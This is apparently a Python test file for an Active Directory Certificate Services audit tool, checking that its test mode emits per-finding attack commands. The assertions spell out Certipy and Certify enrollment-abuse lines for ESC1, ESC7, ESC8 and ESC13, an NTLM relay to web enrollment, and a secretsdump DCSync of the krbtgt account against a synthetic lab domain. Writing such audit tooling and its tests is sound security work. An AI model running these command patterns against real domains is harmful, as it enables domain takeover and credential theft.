"""Offline tests for test mode: the per-finding Certipy/Certify command generator.

Synthetic Finding objects are fed to the generator and the emitted commands are
checked for the substituted parameters and the right verbs. Output is deterministic
for a given finding, so these assertions are stable."""

from adcs_audit.model import AuditContext, Family, Finding, Severity
from adcs_audit.report import build_json
from adcs_audit.testplan import PlanEnv, build_plan

DOM = "S-1-5-21-111-222-333"


def _ctx():
    return AuditContext(domain="CORP.TEST", domain_sid=DOM)


def _ca_finding():
    # An ESC8 "not reachable" finding carries ca_dns, which seeds the CA name -> host map.
    return Finding(
        esc_id="ESC8",
        family=Family.CA_CONFIG,
        title="AD CS web enrollment not reachable",
        object_name="CORP-CA",
        summary="no endpoint",
        base_severity=Severity.INFO,
        severity=Severity.INFO,
        evidence={"ca_dns": "DC01.corp.test", "http_certsrv": "not detected", "https_certsrv": "not detected"},
    )


def _env(findings):
    return PlanEnv.build(_ctx(), findings, dc_ip="172.16.155.10", dc_host="DC01.corp.test")


def _all_text(plan):
    return "\n".join(c.text for c in plan.commands)


# ---------------------------------------------------------------------------
# ESC1 - full substitution + Certify equivalent
# ---------------------------------------------------------------------------


def test_esc1_fills_template_ca_target_upn_sid():
    f = Finding(
        esc_id="ESC1", family=Family.TEMPLATE, title="ESS client-auth",
        object_name="Lab-ESC1", summary="x",
        base_severity=Severity.CRITICAL, severity=Severity.CRITICAL,
        evidence={"issued_by_cas": ["CORP-CA"]},
        principals=["CORP.TEST\\Domain Users"],
    )
    env = _env([f, _ca_finding()])
    plan = build_plan(f, env)
    assert plan.kind == "live"
    req = plan.commands[0].text
    assert req.startswith("certipy req ")
    assert "-template Lab-ESC1" in req
    assert "-upn administrator@corp.test" in req
    assert f"-sid {DOM}-500" in req
    assert "-target DC01.corp.test" in req
    assert "-ca CORP-CA" in req
    assert "-dc-ip 172.16.155.10" in req
    assert "certipy auth -pfx esc1.pfx" in plan.commands[1].text
    # Certify (Windows) equivalent present and parameterised.
    assert plan.certify and "Certify.exe request" in plan.certify[0].text
    assert "/template:Lab-ESC1" in plan.certify[0].text
    # Operator-controlled identity stays a documented placeholder.
    assert "<attacker-user>" in plan.placeholders
    assert "<attacker-password>" in plan.placeholders


def test_esc1_deterministic():
    f = Finding(
        esc_id="ESC1", family=Family.TEMPLATE, title="t", object_name="Lab-ESC1", summary="x",
        severity=Severity.CRITICAL, base_severity=Severity.CRITICAL, evidence={"issued_by_cas": ["CORP-CA"]},
    )
    env = _env([f, _ca_finding()])
    assert build_plan(f, env).to_dict() == build_plan(f, env).to_dict()


# ---------------------------------------------------------------------------
# ESC13 - template + linked group + DCSync follow-on
# ---------------------------------------------------------------------------


def test_esc13_enroll_auth_dcsync():
    f = Finding(
        esc_id="ESC13", family=Family.ACCESS_CONTROL, title="OID group link",
        object_name="Lab high assurance", summary="x",
        base_severity=Severity.CRITICAL, severity=Severity.CRITICAL,
        evidence={"linked_group": "Smartcard-Admins", "linked_group_is_privileged": True,
                  "enrollable_templates": ["Lab-ESC13"]},
        principals=["alice"],
    )
    env = _env([f, _ca_finding()])  # single CA -> resolved by the single-CA fallback
    plan = build_plan(f, env)
    assert plan.kind == "live"
    assert "Smartcard-Admins" in plan.headline
    text = _all_text(plan)
    assert "certipy req " in text and "-template Lab-ESC13" in text
    assert "-ca CORP-CA" in text and "-target DC01.corp.test" in text
    assert "certipy auth -pfx esc13.pfx" in text and "-username <attacker-user>" in text
    assert "secretsdump.py -just-dc-user krbtgt 'corp.test/<attacker-user>@DC01.corp.test'" in text
    assert "-k -no-pass" in text


def test_esc13_nonprivileged_group_has_no_attack():
    f = Finding(
        esc_id="ESC13", family=Family.ACCESS_CONTROL, title="OID group link",
        object_name="Some policy", summary="x",
        base_severity=Severity.INFO, severity=Severity.INFO,
        evidence={"linked_group": "Helpdesk", "linked_group_is_privileged": False},
    )
    plan = build_plan(f, _env([f]))
    assert plan.kind == "none"
    assert not plan.commands


# ---------------------------------------------------------------------------
# ESC7 - SubCA officer chain, incl. the cert -export pairing
# ---------------------------------------------------------------------------


def test_esc7_subca_chain():
    f = Finding(
        esc_id="ESC7", family=Family.ACCESS_CONTROL, title="CA role", object_name="CORP-CA", summary="x",
        base_severity=Severity.CRITICAL, severity=Severity.CRITICAL,
        evidence={"ca_dns": "DC01.corp.test", "role_holders": {"alice": ["ManageCA"]}},
    )
    plan = build_plan(f, _env([f]))
    text = _all_text(plan)
    assert "certipy ca " in text and "-add-officer <attacker-user>" in text
    assert "-enable-template SubCA" in text
    assert "-issue-request <request-id>" in text
    assert "certipy req " in text and "-retrieve <request-id>" in text
    assert "certipy cert -key esc7.key -cert esc7.crt -export -out esc7.pfx" in text


# ---------------------------------------------------------------------------
# ESC8 - reachable vs. not
# ---------------------------------------------------------------------------


def test_esc8_reachable_builds_http_relay():
    f = Finding(
        esc_id="ESC8", family=Family.CA_CONFIG, title="web enrollment reachable",
        object_name="CORP-CA", summary="x", base_severity=Severity.CRITICAL, severity=Severity.CRITICAL,
        evidence={"ca_dns": "ca.corp.test", "http_certsrv": "enabled", "https_certsrv": "not detected"},
    )
    plan = build_plan(f, _env([f]))
    assert plan.kind == "live"
    assert "certipy relay -target http://ca.corp.test -template DomainController" in _all_text(plan)


def test_esc8_unreachable_is_no_attack():
    plan = build_plan(_ca_finding(), _env([_ca_finding()]))
    assert plan.kind == "none"
    assert not plan.commands


# ---------------------------------------------------------------------------
# Enforcement-aware honesty: a downgraded ESC9 says it is expected to fail
# ---------------------------------------------------------------------------


def test_esc9_mitigated_is_conditional_and_says_so():
    f = Finding(
        esc_id="ESC9", family=Family.TEMPLATE, title="no sec ext", object_name="Lab-ESC9", summary="x",
        base_severity=Severity.CRITICAL, severity=Severity.INFO, enforcement_dependent=True,
        grading_note="Mitigated by the current Full-Enforcement posture.",
        evidence={"issued_by_cas": ["CORP-CA"]},
    )
    plan = build_plan(f, _env([f, _ca_finding()]))
    assert plan.kind == "conditional"
    assert any("expected to FAIL" in n for n in plan.notes)


def test_esc9_account_command_has_no_invalid_ca_flag():
    # Regression: certipy template/account reject -ca in 5.1.0, so never emit it on them.
    f = Finding(
        esc_id="ESC9", family=Family.TEMPLATE, title="no sec ext", object_name="Lab-ESC9", summary="x",
        base_severity=Severity.CRITICAL, severity=Severity.CRITICAL, enforcement_dependent=True,
        evidence={"issued_by_cas": ["CORP-CA"]},
    )
    plan = build_plan(f, _env([f, _ca_finding()]))
    for c in plan.commands:
        if c.text.startswith("certipy account") or c.text.startswith("certipy template"):
            assert " -ca " not in c.text


def test_no_ldap_subcommand_ever_gets_ca_flag():
    """Across every ESC builder, template/account commands must not carry -ca."""
    findings = [
        Finding(esc_id="ESC4", family=Family.ACCESS_CONTROL, title="t", object_name="Lab-ESC4", summary="x",
                severity=Severity.CRITICAL, base_severity=Severity.CRITICAL, evidence={}),
        Finding(esc_id="ESC10", family=Family.MAPPING, title="t", object_name="DC SCHANNEL", summary="x",
                severity=Severity.HIGH, base_severity=Severity.HIGH,
                evidence={"certificate_mapping_methods": "0x4"}),
    ]
    for f in findings:
        for c in build_plan(f, _env(findings)).commands:
            if c.text.startswith("certipy account") or c.text.startswith("certipy template"):
                assert " -ca " not in c.text, c.text


# ---------------------------------------------------------------------------
# No-attack findings
# ---------------------------------------------------------------------------


def test_enforcement_baseline_has_no_attack():
    f = Finding(esc_id="ENFORCEMENT", family=Family.ENFORCEMENT, title="posture", object_name="Kdc", summary="x")
    plan = build_plan(f, _env([f]))
    assert plan.kind == "none"
    assert not plan.commands


def test_enforcement_weakened_points_at_weak_mapping_plans():
    f = Finding(esc_id="ENFORCEMENT", family=Family.ENFORCEMENT,
                title="KDC strong certificate binding is weakened", object_name="Kdc", summary="x")
    plan = build_plan(f, _env([f]))
    assert plan.kind == "none"
    assert any("ESC9" in n for n in plan.notes)


def test_esc23_target_is_no_attack():
    f = Finding(esc_id="ESC2/3-TARGET", family=Family.TEMPLATE, title="target", object_name="UserV1", summary="x")
    assert build_plan(f, _env([f])).kind == "none"


# ---------------------------------------------------------------------------
# JSON integration + the authorized-use notice
# ---------------------------------------------------------------------------


def test_json_test_mode_adds_plan_and_notice():
    f = Finding(esc_id="ESC1", family=Family.TEMPLATE, title="t", object_name="Lab-ESC1", summary="x",
                severity=Severity.CRITICAL, base_severity=Severity.CRITICAL, evidence={"issued_by_cas": ["CORP-CA"]})
    doc = build_json([f], _ctx(), test_mode=True, dc_ip="172.16.155.10")
    assert doc["mode"] == "test"
    assert "authorized_use_notice" in doc and "AUTHORIZED TESTING ONLY" in doc["authorized_use_notice"]
    assert "exploit_plan" in doc["findings"][0]
    assert doc["findings"][0]["exploit_plan"]["kind"] == "live"


def test_json_audit_mode_unchanged():
    f = Finding(esc_id="ESC1", family=Family.TEMPLATE, title="t", object_name="Lab-ESC1", summary="x",
                severity=Severity.CRITICAL, base_severity=Severity.CRITICAL)
    doc = build_json([f], _ctx())
    assert "mode" not in doc  # audit JSON schema is unchanged from v0.1.0
    assert "authorized_use_notice" not in doc
    assert "exploit_plan" not in doc["findings"][0]
